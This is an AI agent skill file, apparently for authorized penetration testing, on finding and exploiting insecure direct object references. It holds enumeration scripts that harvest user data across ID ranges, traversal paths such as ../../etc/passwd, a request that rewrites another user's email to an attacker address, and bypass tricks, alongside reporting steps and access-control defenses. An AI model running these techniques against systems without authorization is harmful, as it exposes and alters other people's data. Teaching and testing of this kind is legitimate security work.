---
name: idor
description: "Invoke this skill when the task is authorized testing of insecure direct object references (IDOR): identifying object references, ID enumeration, horizontal and vertical privilege testing, data access and modification, ID obfuscation and method/path bypasses, Burp/ZAP/Python tooling, reporting, and defenses."
---

<!-- Ported from AntiFox (AGPL-3.0), skills/idor-testing -->

# IDOR (Insecure Direct Object Reference) Testing

## Overview

IDOR (Insecure Direct Object Reference) is an access control vulnerability that occurs when an application uses user-supplied input to access a resource directly without verifying that the user has permission to access it. This skill provides methods for detecting, exploiting, and defending against IDOR.

## Vulnerability Principle

The application references resources directly with predictable identifiers (such as IDs or file names) without verifying that the current user has permission to access the resource.

**Example of dangerous code:**
```php
// Directly uses the ID supplied by the user
$file = file_get_contents('/files/' . $_GET['id'] . '.pdf');
```

## Testing Methodology

### 1. Identify Direct Object References

**Common resource types:**
- User ID
- File ID/file name
- Order ID
- Document ID
- Account ID
- Record ID

**Common locations:**
- URL parameters
- POST data
- Cookie values
- HTTP headers
- File paths

### 2. Enumeration Testing

**Sequential ID testing:**
```
/user?id=1
/user?id=2
/user?id=3
```

**UUID testing:**
```
/user?id=550e8400-e29b-41d4-a716-446655440000
/user?id=550e8400-e29b-41d4-a716-446655440001
```

**File name testing:**
```
/files/document1.pdf
/files/document2.pdf
/files/invoice_2024_001.pdf
```

### 3. Horizontal Privilege Testing

**Access other users' resources:**
```
Current user ID: 100
Test: /user?id=101
Test: /user?id=102
```

**Access other users' files:**
```
/files/user100_document.pdf
Test: /files/user101_document.pdf
```

### 4. Vertical Privilege Testing

**A regular user accesses administrator resources:**
```
/admin/users?id=1
/admin/settings
/admin/logs
```

## Exploitation Techniques

### User Information Disclosure

**Enumerate user profiles:**
```bash
# Sequential enumeration
for i in {1..1000}; do
  curl "https://target.com/user?id=$i"
done

# Observe response differences
```

### File Access

**Access other users' files:**
```
/files/invoice_12345.pdf
/files/report_67890.pdf
/files/contract_11111.pdf
```

**Combined with directory traversal:**
```
/files/../admin/config.php
/files/../../etc/passwd
```

### Data Modification

**Modify other users' data:**
```http
POST /api/user/update
Content-Type: application/json

{
  "id": 101,
  "email": "attacker@evil.com"
}
```

### Bulk Operations

**Retrieve data in bulk:**
```python
import requests

for user_id in range(1, 1000):
    response = requests.get(f'https://target.com/api/user/{user_id}')
    if response.status_code == 200:
        print(f"User {user_id}: {response.json()}")
```

## Bypass Techniques

### ID Obfuscation

**Base64 encoding:**
```
Original ID: 123
Encoded: MTIz
URL: /user?id=MTIz
```

**Hash values:**
```
Original ID: 123
Hash: 202cb962ac59075b964b07152d234b70
URL: /user?id=202cb962ac59075b964b07152d234b70
```

### Parameter Name Confusion

**Use different parameter names:**
```
/user?id=123
/user?uid=123
/user?user_id=123
/user?account=123
```

### HTTP Method Bypass

**Try different HTTP methods:**
```
GET /user/123
POST /user/123
PUT /user/123
PATCH /user/123
```

### Path Confusion

**Try different paths:**
```
/api/v1/user/123
/api/user/123
/user/123
/users/123
```

## Tool Usage

### Burp Suite

**Using Intruder:**
1. Intercept the request
2. Send it to Intruder
3. Mark the ID parameter
4. Use a number sequence or a custom list
5. Observe response differences

**Using Repeater:**
1. Modify the ID manually
2. Test different values
3. Observe the responses

### OWASP ZAP

```bash
# Use ZAP for an IDOR scan
zap-cli active-scan --scanners all http://target.com
```

### Python Script

```python
import requests
import json

def test_idor(base_url, user_id_range):
    for user_id in user_id_range:
        url = f"{base_url}/user?id={user_id}"
        response = requests.get(url)
        
        if response.status_code == 200:
            data = response.json()
            print(f"User {user_id}: {data.get('email', 'N/A')}")

test_idor("https://target.com", range(1, 100))
```

## Verification and Reporting

### Verification Steps

1. Confirm that unauthorized resources can be accessed
2. Verify that other users' data can be read, modified, or deleted
3. Assess the impact (data disclosure, privacy violation, etc.)
4. Record the complete PoC
5. Record the confirmed vulnerability with the `report_finding` tool (the platform's only entry point for findings): location, type, severity, reproduction steps/PoC, and remediation.

### Reporting Points

- Vulnerability location and resource identifier
- Unauthorized resources that can be accessed
- Complete exploitation steps and PoC
- Remediation advice (access control, resource mapping, etc.)

## Defenses

### Recommended Measures

1. **Access control verification**
   ```python
   def get_user_data(user_id, current_user_id):
       # Verify permission
       if user_id != current_user_id:
           raise PermissionDenied("Cannot access other user's data")
       
       # Return data
       return db.get_user(user_id)
   ```

2. **Indirect object references**
   ```python
   # Use a mapping table
   user_mapping = {
       'abc123': 100,
       'def456': 101,
       'ghi789': 102
   }
   
   def get_user(mapped_id):
       real_id = user_mapping.get(mapped_id)
       if not real_id:
           raise NotFound()
       return db.get_user(real_id)
   ```

3. **Role-based access control**
   ```python
   def check_permission(user, resource):
       if user.role == 'admin':
           return True
       if resource.owner_id == user.id:
           return True
       return False
   ```

4. **Resource ownership verification**
   ```python
   def update_user_data(user_id, data, current_user):
       user = db.get_user(user_id)
       
       # Verify ownership
       if user.id != current_user.id and current_user.role != 'admin':
           raise PermissionDenied()
       
       # Update data
       db.update_user(user_id, data)
   ```

5. **Use unpredictable identifiers**
   ```python
   import uuid
   
   # Use UUIDs instead of sequential IDs
   resource_id = str(uuid.uuid4())
   ```

6. **Principle of least privilege**
   - Return only data the user is permitted to access
   - Use data filtering
   - Restrict the range of accessible resources

## Notes

- Test only in authorized testing environments
- Avoid accessing or modifying real user data
- Be aware of access control differences between resources
- Mind the request rate during testing to avoid triggering protections
